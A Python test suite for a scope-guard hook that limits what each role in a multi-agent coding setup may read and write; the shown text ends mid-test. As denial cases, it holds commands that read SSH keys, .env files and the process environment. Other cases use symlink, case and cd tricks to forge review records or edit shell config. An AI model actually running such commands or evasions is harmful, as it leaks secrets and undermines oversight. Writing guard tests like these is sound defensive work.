"""scope-guard.py: per-agent read/write scope for my-agent:* agents (docs/specs/my-agent/agents.md, "read and write path limits"; docs/specs/my-agent/security.md)."""
import json
import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from helpers import CLAUDE_HOOK_ENV, clean_task_env, make_task, records, rel, run_hook
import ma_active
import ma_logline

TASK = '261025-probe-task'
L4 = Path(__file__).resolve().parents[1] / 'l4-tools-guards'


CANNOT_READ = ('scope-guard: Cannot tell what this command reads (a path built from a variable, command '
               'substitution, cd to a variable, etc.).')


class ScopeGuardTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name).resolve()
        self.L = self.root / 'proj'
        self.T = make_task(self.L, task=TASK)
        (self.L / 'src').mkdir()
        self.env = dict(CLAUDE_HOOK_ENV, MA_DATA_DIR=str(self.root / 'agent-tasks'))

    def tearDown(self):
        self.tmp.cleanup()

    def hook(self, agent, tool, tool_input, cwd=None, session='sess-1', agent_id=None):
        payload = {'hook_event_name': 'PreToolUse', 'tool_name': tool, 'tool_input': tool_input}
        if session is not None:
            payload['session_id'] = session
        if agent_id is None:   # an isolated agent runs in `agent-<its id>` (F19): by default the folder's owner
            name = Path(cwd).name if cwd else ''
            agent_id = name[len('agent-'):] if name.startswith('agent-') else 'a1'
        if agent is not None:
            payload.update(agent_type=agent, agent_id=agent_id)
        return run_hook('scope-guard.py', None, payload, cwd or self.L, env=self.env)

    def denied(self, *a, **kw):
        r = self.hook(*a, **kw)
        self.assertEqual(r.returncode, 0, r.stderr)
        if not r.stdout:
            return False
        out = json.loads(r.stdout)['hookSpecificOutput']
        self.assertEqual((out['hookEventName'], out['permissionDecision']), ('PreToolUse', 'deny'))
        self.assertTrue(out['permissionDecisionReason'])
        return True

    def reason(self, agent, command):
        r = self.hook(agent, 'Bash', {'command': command})
        self.assertEqual(r.returncode, 0, r.stderr)
        return json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason'] if r.stdout else None

    def guard_lines(self):
        p = self.T / 'run-log.md'
        return [l for l in p.read_text(encoding='utf-8').splitlines() if ' guard: ' in l] if p.exists() else []

    def test_deny_writes_one_guard_line(self):
        r = self.hook('my-agent:coder', 'Bash', {'command': 'cat /etc/hosts'})
        why = json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason']
        lines = self.guard_lines()
        self.assertEqual(len(lines), 1)
        kind, f = ma_logline.parse_line(lines[0])
        self.assertEqual(kind, 'guard')
        self.assertEqual(f, {'hook': 'scope-guard', 'agent': 'my-agent:coder', 'id': 'a1', 'tool': 'Bash',
                             'decision': 'deny', 'why': why, 'cwd': str(self.L)})

    def test_deny_line_ends_with_input_cwd(self):
        self.hook('my-agent:coder', 'Bash', {'command': 'cat /etc/hosts'}, cwd=self.L / 'src')
        self.assertTrue(self.guard_lines()[0].endswith(f'cwd={self.L / "src"}'))

    def test_heredoc_with_backticked_word_is_allowed(self):
        bt = chr(96)
        cmd = f"cat > src/notes.md <<'EOF'\nrun {bt}export{bt} first\nEOF"
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': cmd}))
        self.assertEqual(self.guard_lines(), [])
        unquoted = "cat > src/notes.md <<EOF\n$(printenv)\nEOF"
        self.assertTrue(self.denied('my-agent:coder', 'Bash', {'command': unquoted}))

    def test_allowed_call_writes_no_guard_line(self):
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': 'ls src'}))
        self.assertEqual(self.guard_lines(), [])

    def test_no_active_task_gives_no_verdict(self):
        # the guard applies only while a task is active
        other = self.root / 'elsewhere'
        other.mkdir()
        for tool, ti in (('Bash', {'command': 'ls'}), ('Bash', {'command': 'cat /etc/hosts'}),
                         ('Write', {'file_path': str(other / 'x.md'), 'content': 'x'})):
            r = self.hook('my-agent:coder', tool, ti, cwd=other)
            self.assertEqual((r.returncode, r.stdout), (0, ''), r.stderr)
        self.assertEqual(self.guard_lines(), [])

    def test_unwritable_run_log_keeps_the_deny(self):
        want = json.loads(self.hook('my-agent:coder', 'Bash', {'command': 'cat /etc/hosts'}).stdout)
        (self.T / 'run-log.md').unlink()
        (self.T / 'run-log.md').mkdir()   # a folder: append fails
        r = self.hook('my-agent:coder', 'Bash', {'command': 'cat /etc/hosts'})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(json.loads(r.stdout), want)

    def test_environment_read_denied_with_exact_reason(self):
        env_cases = [('env', 'env'), ('printenv HOME', 'printenv HOME'),
                     ('cat /proc/self/environ', 'cat /proc/self/environ'), ('ls; set', 'set'),
                     ('timeout 5 env | head', 'timeout 5 env')]
        for agent in ('architect', 'plan-reviewer', 'verifier', 'reviewer', 'explorer', 'coder', 'writer'):
            for cmd, seg in env_cases:
                with self.subTest(agent=agent, cmd=cmd):
                    self.assertEqual(self.reason(f'my-agent:{agent}', cmd),
                                     f'my-agent scope-guard: {agent} may not read the environment ({seg})')
        self.assertEqual(self.reason('my-agent:coder', 'cat /nonexistent-outside/x'),
                         f'scope-guard: Outside the read scope of coder: {Path("/nonexistent-outside/x").resolve()}')

    def test_environment_commands_with_a_command_pass(self):
        for cmd in ('env -i python3 -V', 'set -e', 'export VAR=x', 'declare -x VAR=1', 'ls $HOME/x'):
            with self.subTest(cmd=cmd):
                reason = self.reason('my-agent:coder', cmd)
                self.assertNotIn('environment', reason or '')
        for cmd in ('env -i python3 -V', 'set -e', 'export VAR=x'):
            self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': cmd}), cmd)

    def test_environment_read_by_l1_is_silent(self):
        for agent in (None, 'Explore'):
            self.assertFalse(self.denied(agent, 'Bash', {'command': 'printenv'}), agent)

    def test_not_applicable_is_silent(self):
        for agent in (None, 'Explore', 'general-purpose'):
            r = self.hook(agent, 'Read', {'file_path': str(self.root / '.env')})
            self.assertEqual((r.returncode, r.stdout), (0, ''), agent)

    def test_researcher_reads_location_not_outside(self):
        self.assertFalse(self.denied('my-agent:researcher', 'Read', {'file_path': str(self.L / 'src/a.py')}))
        self.assertTrue(self.denied('my-agent:researcher', 'Read', {'file_path': '/Applications/x'}))
        self.assertFalse(self.denied('my-agent:researcher', 'Read', {'file_path': str(self.T / 'work/n.md')}))
        self.assertFalse(self.denied('my-agent:researcher', 'Write', {'file_path': str(self.T / 'background/n.md')}))
        self.assertTrue(self.denied('my-agent:researcher', 'Write', {'file_path': str(self.T / 'plan.md')}))
        self.assertFalse(self.denied('my-agent:researcher', 'WebFetch', {'url': 'https://e.com', 'prompt': 'x'}))

    def test_researcher_write_roots_follow_approval(self):
        """Before approval the researcher writes only `background/`; after it also `work/` (criterion 6)."""
        w = lambda d: self.hook('my-agent:researcher', 'Write', {'file_path': str(self.T / d / 'n.md')})
        plan = {'file_path': str(self.T / 'plan.md')}
        r = w('work')
        self.assertIn('Outside the write scope of researcher:',
                      json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason'])
        self.assertFalse(self.denied('my-agent:researcher', 'Write', {'file_path': str(self.T / 'background/n.md')}))
        self.assertTrue(self.denied('my-agent:researcher', 'Write', plan))
        (self.T / 'plan.md').write_text('# Plan\n\n## Approval\n\n- Approved 2026-11-24 10:00 G1b\n')
        for d in ('work', 'background'):
            self.assertFalse(self.denied('my-agent:researcher', 'Write', {'file_path': str(self.T / d / 'n.md')}), d)
        self.assertTrue(self.denied('my-agent:researcher', 'Write', plan))

    def test_secret_denied_for_all(self):
        (self.L / '.env').write_text('K=v')
        for agent in ('architect', 'plan-reviewer', 'verifier', 'reviewer', 'explorer', 'coder', 'writer'):
            with self.subTest(agent=agent):
                self.assertTrue(self.denied(f'my-agent:{agent}', 'Read', {'file_path': str(self.L / '.env')}))
        for name in ('.env.local', 'server.pem', 'id.key'):
            self.assertTrue(self.denied('my-agent:coder', 'Read', {'file_path': str(self.L / name)}), name)
        self.assertTrue(self.denied('my-agent:coder', 'Bash', {'command': 'cat ~/.ssh/id_rsa'}))
        self.assertTrue(self.denied('my-agent:coder', 'Grep', {'pattern': 'x', 'path': str(Path.home() / '.aws')}))
        self.assertTrue(self.denied('my-agent:coder', 'Write', {'file_path': str(self.L / '.env')}))

    def test_judge_writes_own_file_only(self):
        self.assertFalse(self.denied('my-agent:verifier', 'Write', {'file_path': str(self.T / 'verify.md')}))
        self.assertTrue(self.denied('my-agent:verifier', 'Write', {'file_path': str(self.T / 'review.md')}))
        self.assertFalse(self.denied('my-agent:reviewer', 'Write', {'file_path': str(self.T / 'review.md')}))
        self.assertFalse(self.denied('my-agent:architect', 'Write', {'file_path': str(self.T / 'plan.md'), 'content': 'x'}))
        self.assertTrue(self.denied('my-agent:architect', 'Write', {'file_path': str(self.L / 'src/a.py')}))
        self.assertFalse(self.denied('my-agent:plan-reviewer', 'Write', {'file_path': str(self.T / 'plan-review.md')}))
        self.assertFalse(self.denied('my-agent:scope-reviewer', 'Write', {'file_path': str(self.T / 'scope-review.md')}))
        self.assertTrue(self.denied('my-agent:scope-reviewer', 'Write', {'file_path': str(self.T / 'scope.md')}))
        self.assertTrue(self.denied('my-agent:scope-reviewer', 'Edit', {'file_path': str(self.T / 'plan.md')}))
        self.assertFalse(self.denied('my-agent:explorer', 'Write', {'file_path': str(self.T / 'explore.md')}))

    def test_explorer_writes_only_explore_md(self):
        ex = 'my-agent:explorer'
        self.assertFalse(self.denied(ex, 'Write', {'file_path': str(self.T / 'explore.md')}))
        sibling = self.T.parent / 'other-task' / 'explore.md'
        for path in (self.T / 'scope.md', self.T / 'work' / 'x.md', self.T / 'explore.md.tmp', self.L / 'src/a.py', sibling):
            self.assertTrue(self.denied(ex, 'Write', {'file_path': str(path)}), path)
        self.assertTrue(self.denied(ex, 'Bash', {'command': f'echo x > {self.T / "explore.md"}'}))

    def test_gate_analyst_scope(self):
        a = 'my-agent:gate-analyst'
        (self.T / 'gate-tally.md').write_text('t')
        for name in ('gate-tally.md', 'gate-report.md'):
            self.assertFalse(self.denied(a, 'Read', {'file_path': str(self.T / name)}), name)
        self.assertFalse(self.denied(a, 'Write', {'file_path': str(self.T / 'gate-report.md')}))
        for name in ('plan.md', 'run-log.md', 'intake.md', 'work/x.md'):
            self.assertTrue(self.denied(a, 'Read', {'file_path': str(self.T / name)}), name)
        self.assertTrue(self.denied(a, 'Read', {'file_path': str(self.L / 'src/a.py')}))
        self.assertTrue(self.denied(a, 'Write', {'file_path': str(self.T / 'gate-tally.md')}))
        self.assertTrue(self.denied(a, 'Write', {'file_path': str(self.T / 'work/x.md')}))
        self.assertTrue(self.denied(a, 'Write', {'file_path': str(self.root / 'outside' / 'x.md')}))
        self.assertTrue(self.denied(a, 'Bash', {'command': 'echo x > gate-report.md'}))
        self.assertTrue(self.denied(a, 'WebFetch', {'url': 'https://e.com', 'prompt': 'x'}))

    def test_judge_bash_is_read_only(self):
        self.assertTrue(self.denied('my-agent:reviewer', 'Bash', {'command': "sed -i '' s/a/b/ src/x"}))
        self.assertTrue(self.denied('my-agent:verifier', 'Bash', {'command': 'git stash'}))
        self.assertTrue(self.denied('my-agent:explorer', 'Bash', {'command': 'ls > out.txt'}))
        self.assertFalse(self.denied('my-agent:verifier', 'Bash', {'command': 'python3 -m unittest 2>&1 | tail -5'}))
        self.assertFalse(self.denied('my-agent:reviewer', 'Bash', {'command': 'git diff && git status --porcelain'}))
        self.assertFalse(self.denied('my-agent:explorer', 'Bash', {'command': 'grep -rn foo src/'}))
        self.assertTrue(self.denied('my-agent:explorer', 'Bash', {'command': 'cat /etc/hosts'}))

    def test_reads_stay_in_location(self):
        self.assertFalse(self.denied('my-agent:explorer', 'Glob', {'pattern': '**/*.py'}))
        self.assertFalse(self.denied('my-agent:explorer', 'Grep', {'pattern': 'x'}))
        self.assertTrue(self.denied('my-agent:explorer', 'Grep', {'pattern': 'x', 'path': str(self.root)}))
        self.assertTrue(self.denied('my-agent:architect', 'Read', {'file_path': '/etc/hosts'}))
        self.assertTrue(self.denied('my-agent:architect', 'Glob', {'pattern': '/etc/*'}))

    def test_writer_reference_files(self):
        ref = self.L / 'docs' / 'ref.md'
        ref.parent.mkdir(exist_ok=True)
        ref.write_text('r')
        self.assertTrue(self.denied('my-agent:writer', 'Read', {'file_path': '/Applications/x'}))
        (self.T / 'plan.md').write_text('# Plan\n\n## Reference files\n\n- `docs/ref.md`\n\n## Approval\n')
        self.assertFalse(self.denied('my-agent:writer', 'Read', {'file_path': str(ref)}))
        self.assertFalse(self.denied('my-agent:writer', 'Write', {'file_path': str(self.T / 'prototype/index.html')}))
        self.assertTrue(self.denied('my-agent:writer', 'Write', {'file_path': str(ref)}))

    def test_writer_gate_report_paths(self):
        """The writer writes `<T>/report/` and the single file `<T>/report-ko.json` (criterion 4)."""
        w = lambda f: self.denied('my-agent:writer', 'Write', {'file_path': str(self.T / f)})  # noqa: E731
        self.assertFalse(w('report/G3.md'))
        self.assertFalse(w('report-ko.json'))
        for f in ('scope.md', 'report-ko.json.bak', 'verify.md'):
            self.assertTrue(w(f), f)

    def snapshot(self, T=None):
        ((T or self.T) / 'records-before.json').write_text('{"dirs": [], "files": {}}', encoding='utf-8')

    def record_folders(self, *names):
        for n in names:
            (self.L / 'docs' / n).mkdir(parents=True, exist_ok=True)

    def test_writer_writes_records_during_the_step(self):
        """With the snapshot, the writer writes the two record folders and nothing else under docs/ (criterion 7)."""
        self.record_folders('decisions', 'backlog')
        self.snapshot()
        for f in ('decisions/2026-12-03-x.md', 'backlog/2026-12-03-y.md'):
            self.assertFalse(self.denied('my-agent:writer', 'Write', {'file_path': str(self.L / 'docs' / f)}), f)
        self.assertFalse(self.denied('my-agent:writer', 'Edit', {'file_path': str(self.L / 'docs/backlog/README.md'),
                                                                 'old_string': 'a', 'new_string': 'b'}))
        self.assertTrue(self.denied('my-agent:writer', 'Write', {'file_path': str(self.L / 'docs' / 'other.md')}))
        for agent in ('researcher', 'explorer', 'verifier', 'reviewer'):
            self.assertTrue(self.denied(f'my-agent:{agent}', 'Write',
                                        {'file_path': str(self.L / 'docs/decisions/2026-12-03-x.md')}), agent)

    def unit_list(self, *names):
        p = self.L / '.claude' / 'rules' / 'project-units.md'
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text('# Project units\n\n' + ''.join(f'- Unit: {n} <- {n}/**\n' for n in names), encoding='utf-8')

    def test_writer_writes_unit_and_common_folders_with_a_unit_list(self):
        """With a unit list, the roots are `common/` and each listed unit folder, also one that does not exist yet."""
        self.record_folders('decisions', 'backlog')
        self.unit_list('api')
        self.snapshot()
        w = lambda f: self.denied('my-agent:writer', 'Write', {'file_path': str(self.L / f)})  # noqa: E731
        for f in ('docs/decisions/api/2026-12-03-x.md', 'docs/backlog/common/2026-12-03-y.md'):
            self.assertFalse(w(f), f)
        for f in ('docs/decisions/2026-12-03-x.md', 'docs/decisions/billing/2026-12-03-x.md', 'docs/' + 'specs/x.md',
                  '.claude/rules/project-units.md', 'docs/other.md'):
            self.assertTrue(w(f), f)

    def test_writer_has_no_unit_folder_before_the_step(self):
        self.record_folders('decisions', 'backlog')
        self.unit_list('api')
        self.assertTrue(self.denied('my-agent:writer', 'Write',
                                    {'file_path': str(self.L / 'docs/decisions/api/2026-12-03-x.md')}))

    def test_writer_has_no_roots_under_a_missing_top_folder(self):
        self.record_folders('decisions')
        self.unit_list('api')
        self.snapshot()
        self.assertFalse(self.denied('my-agent:writer', 'Write',
                                     {'file_path': str(self.L / 'docs/decisions/common/2026-12-03-x.md')}))
        self.assertTrue(self.denied('my-agent:writer', 'Write',
                                    {'file_path': str(self.L / 'docs/backlog/api/2026-12-03-y.md')}))

    def test_writer_has_no_records_before_the_step(self):
        """Without the snapshot, both writes are denied (criterion 7)."""
        self.record_folders('decisions', 'backlog')
        for f in ('decisions/2026-12-03-x.md', 'backlog/2026-12-03-y.md'):
            self.assertTrue(self.denied('my-agent:writer', 'Write', {'file_path': str(self.L / 'docs' / f)}), f)

    def test_writer_does_not_create_a_missing_folder(self):
        """A folder that does not exist is no write root (criterion 5)."""
        self.record_folders('decisions')
        self.snapshot()
        self.assertFalse(self.denied('my-agent:writer', 'Write', {'file_path': str(self.L / 'docs/decisions/2026-12-03-x.md')}))
        self.assertTrue(self.denied('my-agent:writer', 'Write', {'file_path': str(self.L / 'docs/backlog/2026-12-03-y.md')}))

    def test_no_records_when_the_location_is_the_data_folder(self):
        """A task outside any project (location = data folder) keeps no records: no extra root (criterion 5)."""
        data = self.root / 'agent-tasks'
        T = make_task(data, task=TASK, git=False)
        (data / 'docs' / 'decisions').mkdir(parents=True)
        self.snapshot(T)
        page = data / 'docs' / 'decisions' / '001-x.md'
        self.assertTrue(self.denied('my-agent:writer', 'Write', {'file_path': str(page)}, cwd=data))
        self.assertFalse(self.denied('my-agent:writer', 'Write', {'file_path': str(T / 'work' / 'n.md')}, cwd=data))

    def test_writer_cannot_write_the_old_blueprint(self):
        """`docs/blueprint/` is no write root any more, also during the step (criterion 6)."""
        self.record_folders('decisions', 'backlog', 'blueprint')
        page = self.L / 'docs' / 'blueprint' / 'decisions.md'
        self.assertTrue(self.denied('my-agent:writer', 'Write', {'file_path': str(page)}))
        self.snapshot()
        self.assertTrue(self.denied('my-agent:writer', 'Write', {'file_path': str(page)}))

    def test_coder_may_edit_records_as_planned_work(self):
        """The coder in the main tree has no denial on the record folders, before or during the step (criterion 7)."""
        self.record_folders('decisions', 'backlog')
        for f in ('decisions/2026-12-03-x.md', 'backlog/2026-12-03-y.md'):
            self.assertFalse(self.denied('my-agent:coder', 'Write', {'file_path': str(self.L / 'docs' / f)}), f)
        self.snapshot()
        self.assertFalse(self.denied('my-agent:coder', 'Write', {'file_path': str(self.L / 'docs/decisions/2026-12-03-x.md')}))

    def scratch(self, sid='sess-1', slug='x-slug'):
        return Path('/tmp').resolve() / f'claude-{os.getuid()}' / slug / sid / 'scratchpad' / 'n.txt'

    def test_session_command_output_is_readable(self):
        """The output files of the session's own commands (`tasks/`, `tool-results/`) are read roots; the session
        record and another session's files are not."""
        tasks = self.scratch().parent.parent / 'tasks' / 'b1.output'
        projects = self.root / 'claude-projects'
        results = projects / 'x-slug' / 'sess-1' / 'tool-results' / 'b1.txt'
        self.env = {**(self.env or {}), 'MA_CLAUDE_PROJECTS': str(projects)}
        for agent in ('coder', 'verifier', 'reviewer'):
            for tool, ti in (('Read', {'file_path': str(tasks)}), ('Bash', {'command': f'tail -5 {tasks}'}),
                             ('Read', {'file_path': str(results)}), ('Grep', {'pattern': 'x', 'path': str(results)})):
                with self.subTest(agent=agent, tool=tool):
                    self.assertFalse(self.denied(f'my-agent:{agent}', tool, ti))
            for path in (projects / 'x-slug' / 'sess-1.jsonl', projects / 'x-slug' / 'other' / 'tool-results' / 'b.txt',
                         self.scratch('other-id').parent.parent / 'tasks' / 'b.output'):
                with self.subTest(agent=agent, path=str(path)):
                    self.assertTrue(self.denied(f'my-agent:{agent}', 'Read', {'file_path': str(path)}))
        self.assertTrue(self.denied('my-agent:gate-analyst', 'Read', {'file_path': str(results)}))

    def test_read_roots(self):
        outside = self.root / 'outside'
        outside.mkdir()
        (self.T / 'plan.md').write_text(f'# Plan\n\n## Reference files\n\n- `{outside / "ref.md"}`\n\n## Approval\n')
        plugin = Path(__file__).resolve().parents[1]
        data = self.root / 'agent-tasks'
        ok = [data / 'feedback.md', plugin / 'SKILL.md', self.scratch(), outside / 'ref.md', self.L / 'src' / 'a.py']
        for agent in ('explorer', 'architect', 'plan-reviewer', 'verifier', 'reviewer', 'coder', 'writer',
                      'researcher'):
            for path in ok:
                with self.subTest(agent=agent, path=str(path)):
                    self.assertFalse(self.denied(f'my-agent:{agent}', 'Read', {'file_path': str(path)}))
            with self.subTest(agent=agent, case='denied'):
                for path in ('/Applications/x', self.scratch('other-id')):
                    r = self.hook(f'my-agent:{agent}', 'Read', {'file_path': str(path)})
                    reason = json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason']
                    self.assertEqual(reason, f'scope-guard: Outside the read scope of {agent}: {Path(path).resolve()}')
                for sid in (None, ''):
                    r = self.hook(f'my-agent:{agent}', 'Read', {'file_path': str(self.scratch())}, session=sid)
                    self.assertIn('Outside the read scope', json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason'])
                self.assertTrue(self.denied(f'my-agent:{agent}', 'Read', {'file_path': str(self.scratch('..'))}))

    def test_gate_analyst_keeps_two_files(self):
        a = 'my-agent:gate-analyst'
        plugin = Path(__file__).resolve().parents[1]
        for path in (self.root / 'agent-tasks' / 'feedback.md', plugin / 'SKILL.md', self.scratch(),
                     self.L / 'src' / 'a.py'):
            self.assertTrue(self.denied(a, 'Read', {'file_path': str(path)}), str(path))

    def test_reference_secret_still_denied(self):
        outside = self.root / 'outside'
        outside.mkdir()
        (self.T / 'plan.md').write_text(f'# Plan\n\n## Reference files\n\n- `~/.ssh/id_rsa`\n- `{outside / ".env"}`\n')
        for agent in ('researcher', 'writer', 'coder', 'explorer'):
            for path in (Path.home() / '.ssh' / 'id_rsa', outside / '.env'):
                reason = json.loads(self.hook(f'my-agent:{agent}', 'Read', {'file_path': str(path)}).stdout)
                self.assertEqual(reason['hookSpecificOutput']['permissionDecisionReason'],
                                 f'scope-guard: Secret paths are not read or written: {path}')
            self.assertEqual(self.reason(f'my-agent:{agent}', 'printenv'),
                             f'my-agent scope-guard: {agent} may not read the environment (printenv)')

    def test_explorer_bash_reads_data_folder(self):
        data = self.root / 'agent-tasks'
        self.assertFalse(self.denied('my-agent:explorer', 'Bash', {'command': f'grep -rn x {data}'}))
        self.assertFalse(self.denied('my-agent:explorer', 'Bash', {'command': f'cat {data / "feedback.md"}'}))

    def test_environment_read_in_substitutions_and_wrappers(self):
        cases = [('echo $(printenv)', 'printenv'), ('echo "$(env)"', 'env'), ('printenv $(date)', 'printenv $(date)'),
                 ('setsid env', 'setsid env'), ('python3 -c "import os;print(os.environ)"',
                                                'python3 -c import os;print(os.environ)'),
                 ('python3 -c "from os import environ; print(environ)"',
                  'python3 -c from os import environ; print(environ)'),
                 ('echo $(printenv HOME)', 'printenv HOME')]
        for cmd, seg in cases:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.reason('my-agent:coder', cmd),
                                 f'my-agent scope-guard: coder may not read the environment ({seg})')
        self.assertEqual(self.reason('my-agent:coder', 'echo $(date)'), CANNOT_READ)
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': 'python3 -c "print(1)"'}))

    def test_literal_variable_paths(self):
        coder, L = 'my-agent:coder', self.L
        (L / 'a').mkdir()
        (L / 'a' / 'b').write_text('x')
        self.assertFalse(self.denied(coder, 'Bash', {'command': f'P={L}/a; cat $P/b'}))
        self.assertEqual(self.reason(coder, 'P=/etc; cat $P/hosts'),
                         f'scope-guard: Outside the read scope of coder: {Path("/etc/hosts").resolve()}')
        ssh = Path.home() / '.ssh'
        self.assertEqual(self.reason(coder, f'P={ssh}; cat $P/id_rsa'),
                         f'scope-guard: Secret paths are not read or written: {(ssh / "id_rsa").resolve()}')
        for cmd in (f'false && P={L}/a; cat $P/etc/passwd', f'P={L}/a; P=/etc; cat $P/passwd'):
            with self.subTest(cmd=cmd):
                self.assertEqual(self.reason(coder, cmd), CANNOT_READ)

    def test_relative_and_cd_reads(self):
        ex ='my-agent:explorer'
        (self.L / 'README.md').write_text('r')
        self.assertFalse(self.denied(ex, 'Bash', {'command': 'cat ../README.md'}, cwd=self.L / 'src'))
        self.assertFalse(self.denied(ex, 'Bash', {'command': 'cd src && cat ../README.md'}))
        self.assertEqual(self.reason(ex, 'cat ../../outside.txt'),
                         f'scope-guard: Outside the read scope of explorer: {(self.L.parent.parent / "outside.txt")}')
        for cmd in ('cat $D/x', 'cd "$D" && cat x'):
            self.assertEqual(self.reason(ex, cmd), 'scope-guard: Cannot tell what this command reads (a path built from a variable, command substitution, cd to a variable, etc.).')

    def test_coder_in_worktree_of_linked_location(self):
        main = self.root / 'main'
        common = main / '.git'
        for n in ('loc', 'agent-x'):
            (common / 'worktrees' / n).mkdir(parents=True)
            (common / 'worktrees' / n / 'commondir').write_text('../..\n')
        loc = self.root / 'loc'
        T = make_task(loc, task=TASK, git=False)
        (loc / '.git').write_text(f'gitdir: {common / "worktrees" / "loc"}\n')
        W = loc / '.claude' / 'worktrees' / 'agent-x'
        (W / 'src').mkdir(parents=True)
        (W / '.git').write_text(f'gitdir: {common / "worktrees" / "agent-x"}\n')
        c = 'my-agent:coder'
        self.assertFalse(self.denied(c, 'Write', {'file_path': str(W / 'src/a.py'), 'content': 'x'}, cwd=W))
        self.assertFalse(self.denied(c, 'Read', {'file_path': str(W / 'src/a.py')}, cwd=W))
        self.assertTrue(self.denied(c, 'Write', {'file_path': str(W / '.git/x'), 'content': 'x'}, cwd=W))

    def test_coder_worktree_writes(self):
        (self.L / '.git' / 'worktrees' / 'agent-x').mkdir(parents=True)
        W = self.L / '.claude' / 'worktrees' / 'agent-x'
        (W / 'src').mkdir(parents=True)
        (W / '.git').write_text(f"gitdir: {self.L / '.git' / 'worktrees' / 'agent-x'}\n")
        self.assertFalse(self.denied('my-agent:coder', 'Write', {'file_path': str(W / 'src/a.py')}, cwd=W))
        self.assertFalse(self.denied('my-agent:coder', 'Write', {'file_path': str(W / 'docs/decisions/2026-12-03-x.md')}, cwd=W))   # records: planned work (criterion 7)
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': 'touch src/b.py'}, cwd=W))
        self.assertTrue(self.denied('my-agent:coder', 'Write', {'file_path': str(self.L / 'src/a.py')}, cwd=W))
        self.assertTrue(self.denied('my-agent:coder', 'Write', {'file_path': str(records(self.L) / 'x/y')}, cwd=W))
        self.assertFalse(self.denied('my-agent:coder', 'Read', {'file_path': str(self.T / 'plan.md')}, cwd=W))

    def test_main_tree_coder_in_a_session_moved_to_another_agents_worktree(self):
        """The session's folder is the worktree of another coder (`agent-x`); a coder called without isolation
        inherits that `cwd` but is a main-tree coder: it writes the task location, not that worktree."""
        (self.L / '.git' / 'worktrees' / 'agent-x').mkdir(parents=True)
        W = self.L / '.claude' / 'worktrees' / 'agent-x'
        (W / 'src').mkdir(parents=True)
        (W / '.git').write_text(f"gitdir: {self.L / '.git' / 'worktrees' / 'agent-x'}\n")
        c, other = 'my-agent:coder', dict(cwd=W, agent_id='y')
        self.assertFalse(self.denied(c, 'Write', {'file_path': str(self.L / 'src/a.py'), 'content': 'x'}, **other))
        self.assertFalse(self.denied(c, 'Bash', {'command': f'touch {self.L}/src/b.py'}, **other))
        self.assertFalse(self.denied(c, 'Read', {'file_path': str(self.L / 'src/a.py')}, **other))
        # a relative path still resolves against the real folder, which is not this coder's
        self.assertTrue(self.denied(c, 'Bash', {'command': 'touch src/b.py'}, **other))
        self.assertTrue(self.denied(c, 'Write', {'file_path': str(W / 'src/a.py'), 'content': 'x'}, **other))
        self.assertTrue(self.denied(c, 'Write', {'file_path': str(self.T / 'plan.md'), 'content': 'x'}, **other))
        self.assertTrue(self.denied(c, 'Write', {'file_path': str(self.L / '.git/config'), 'content': 'x'}, **other))
        # no agent id at all: not the owner either
        self.assertTrue(self.denied(c, 'Write', {'file_path': str(W / 'src/a.py'), 'content': 'x'}, cwd=W, agent_id=''))
        # the owner keeps its worktree and stays out of the main tree
        self.assertFalse(self.denied(c, 'Write', {'file_path': str(W / 'src/a.py'), 'content': 'x'}, cwd=W))
        self.assertTrue(self.denied(c, 'Write', {'file_path': str(self.L / 'src/a.py'), 'content': 'x'}, cwd=W))

    def test_coder_main_tree(self):
        self.assertFalse(self.denied('my-agent:coder', 'Edit', {'file_path': str(self.L / 'src/a.py')}))
        self.assertTrue(self.denied('my-agent:coder', 'Edit', {'file_path': str(self.T / 'plan.md')}))
        self.assertTrue(self.denied('my-agent:coder', 'Bash', {'command': f'rm -rf {rel()}'}))
        self.assertTrue(self.denied('my-agent:coder', 'Bash', {'command': 'echo x > "$OUT"'}))
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': 'python3 -m unittest'}))

    def test_coder_cannot_reach_records_by_case_cd_or_link(self):
        for raw in (rel().upper(), rel().swapcase()):
            with self.subTest(raw=raw):
                self.assertTrue(self.denied('my-agent:coder', 'Write',
                                            {'file_path': str(self.L / raw / TASK / 'review.md'), 'content': 'x'}))
        head, _, tail = rel().rpartition('/')
        cd = f'cd {head} && echo "BLOCKER 0" > {tail}/{TASK}/review.md' if head else \
            f'cd {tail} && echo "BLOCKER 0" > {TASK}/review.md'
        for cmd in (cd,
                    f'ln -s {rel()}/{TASK} x && echo "BLOCKER 0" > x/review.md',
                    f'rm {rel()}/.ACTIVE'):
            with self.subTest(cmd=cmd):
                self.assertTrue(self.denied('my-agent:coder', 'Bash', {'command': cmd}))

    def test_coder_cannot_write_git_or_claude_config(self):
        for rel in ('.git/hooks/pre-commit', '.git/config', '.claude/settings.json',
                    '.claude/worktrees/agent-other/src/a.py'):
            with self.subTest(rel=rel):
                self.assertTrue(self.denied('my-agent:coder', 'Write', {'file_path': str(self.L / rel), 'content': 'x'}))
        self.assertTrue(self.denied('my-agent:coder', 'Bash', {'command': 'ln -s "$HOME/.zshrc" z && echo e >> z'}))

    def test_worktree_coder_cannot_write_its_git_file(self):
        (self.L / '.git' / 'worktrees' / 'agent-x').mkdir(parents=True)
        W = self.L / '.claude' / 'worktrees' / 'agent-x'
        W.mkdir(parents=True)
        (W / '.git').write_text(f"gitdir: {self.L / '.git' / 'worktrees' / 'agent-x'}\n")
        self.assertTrue(self.denied('my-agent:coder', 'Write', {'file_path': str(W / '.git'), 'content': 'x'}, cwd=W))
        self.assertFalse(self.denied('my-agent:coder', 'Write', {'file_path': str(W / 'a.py'), 'content': 'x'}, cwd=W))

    def test_architect_cannot_add_approval_or_prototype(self):
        plan = self.T / 'plan.md'
